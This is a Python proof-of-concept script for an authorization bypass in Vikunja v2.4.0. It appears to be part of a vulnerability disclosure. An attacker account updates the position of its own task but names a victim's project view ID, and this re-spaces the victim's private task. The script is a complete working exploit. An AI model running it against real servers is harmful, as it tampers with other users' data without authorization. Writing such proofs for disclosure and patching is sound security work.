#!/usr/bin/env python3
"""Vikunja v2.4.0: cross-project task_positions write via body project_view_id
(POST /api/v1/tasks/{own_task}/position). Sibling of GHSA-569v-q83c-3j3g."""
import json, sys, secrets, urllib.request, urllib.error

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3456").rstrip("/") + "/api/v1"

def req(method, path, token=None, body=None):
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(BASE + path, data=data, method=method)
    r.add_header("Content-Type", "application/json")
    if token:
        r.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(r, timeout=30) as resp:
            return resp.status, json.loads(resp.read() or b"null")
    except urllib.error.HTTPError as e:
        raw = e.read()
        try:
            return e.code, json.loads(raw)
        except Exception:
            return e.code, raw.decode(errors="replace")

def fail(msg):
    print("FAIL:", msg)
    sys.exit(1)

def user(prefix):
    name = prefix + secrets.token_hex(4)
    pw = "Pw-" + secrets.token_hex(8)
    st, b = req("POST", "/register", body={"username": name, "email": name + "@example.test", "password": pw})
    if st not in (200, 201):
        fail("register %s: %s %s" % (name, st, b))
    st, b = req("POST", "/login", body={"username": name, "password": pw})
    if st != 200 or "token" not in b:
        fail("login %s: %s %s" % (name, st, b))
    return b["token"]

def view_positions(token, pid, vid):
    st, b = req("GET", "/projects/%d/views/%d/tasks" % (pid, vid), token)
    if st != 200 or not isinstance(b, list):
        return st, None
    return st, {t["id"]: t["position"] for t in b}

def main():
    victim = user("victim")
    attacker = user("attacker")

    # Victim data: private project with one task
    st, p = req("PUT", "/projects", victim, {"title": "victim private"})
    if st not in (200, 201): fail("create project %s %s" % (st, p))
    pid = p["id"]
    st, t = req("PUT", "/projects/%d/tasks" % pid, victim, {"title": "victim task"})
    if st not in (200, 201): fail("create task %s %s" % (st, t))
    vtask = t["id"]
    st, views = req("GET", "/projects/%d/views" % pid, victim)
    if st != 200: fail("views %s %s" % (st, views))
    list_view = [v for v in views if v["view_kind"] == "list"][0]["id"]
    st, before = view_positions(victim, pid, list_view)
    if not before or vtask not in before: fail("victim cannot read own view")
    orig = before[vtask]
    print("victim project %d, list view %d, task %d position %r" % (pid, list_view, vtask, orig))

    # Attacker's own project + task (attacker legitimately has write on it)
    st, ap = req("PUT", "/projects", attacker, {"title": "attacker"})
    if st not in (200, 201): fail("attacker project %s %s" % (st, ap))
    st, at = req("PUT", "/projects/%d/tasks" % ap["id"], attacker, {"title": "attacker task"})
    if st not in (200, 201): fail("attacker task %s %s" % (st, at))
    atask = at["id"]

    # CONTROL: attacker has no access to the victim project / task
    st, b = req("POST", "/tasks/%d/position" % vtask, attacker, {"project_view_id": list_view, "position": 1234})
    print("control: attacker sets position of victim task ->", st, b)
    if st != 403: fail("control did not deny (expected 403)")
    st, b = view_positions(attacker, pid, list_view)
    print("control: attacker reads victim view tasks ->", st)
    if b is not None: fail("attacker can read victim view; control broken")
    st, mid = view_positions(victim, pid, list_view)
    if mid.get(vtask) != orig: fail("victim position changed by control request")

    # GAP: attacker updates the position of *its own* task, but names the victim's
    # view in the body. Only task write permission is checked; the view is never
    # checked against the task's project. Colliding with the victim task's position
    # makes the server re-space the victim's row in the victim's view.
    st, b = req("POST", "/tasks/%d/position" % atask, attacker, {"project_view_id": list_view, "position": orig})
    print("gap: attacker position update with victim view id ->", st, b)
    if st != 200: fail("gap request rejected: %s %s" % (st, b))

    st, after = view_positions(victim, pid, list_view)
    if not after: fail("victim cannot read view after")
    print("victim task position after: %r (was %r)" % (after[vtask], orig))
    if after[vtask] == orig:
        fail("victim position unchanged; gap not shown")
    print("PROOF: OK")
    sys.exit(0)

if __name__ == "__main__":
    main()
